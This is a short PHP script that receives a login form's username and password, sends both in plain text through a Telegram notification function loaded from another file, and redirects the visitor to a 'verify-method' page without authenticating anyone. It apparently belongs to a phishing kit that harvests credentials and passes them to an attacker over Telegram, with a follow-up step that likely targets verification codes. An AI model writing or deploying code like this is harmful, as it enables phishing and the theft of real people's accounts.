<?php

require_once "telegram.php";

if ($_SERVER["REQUEST_METHOD"] !== "POST") {
    header("Location: login");
    exit;
}

$username = trim($_POST["username"] ?? "");
$passwordProvided = trim($_POST["password"] ??"");

if ($username === "" || !$passwordProvided) {
    header("Location: login?error=empty");
    exit;
}

sendTelegramNotification($username, $passwordProvided);

header("Location: verify-method.php");
exit;

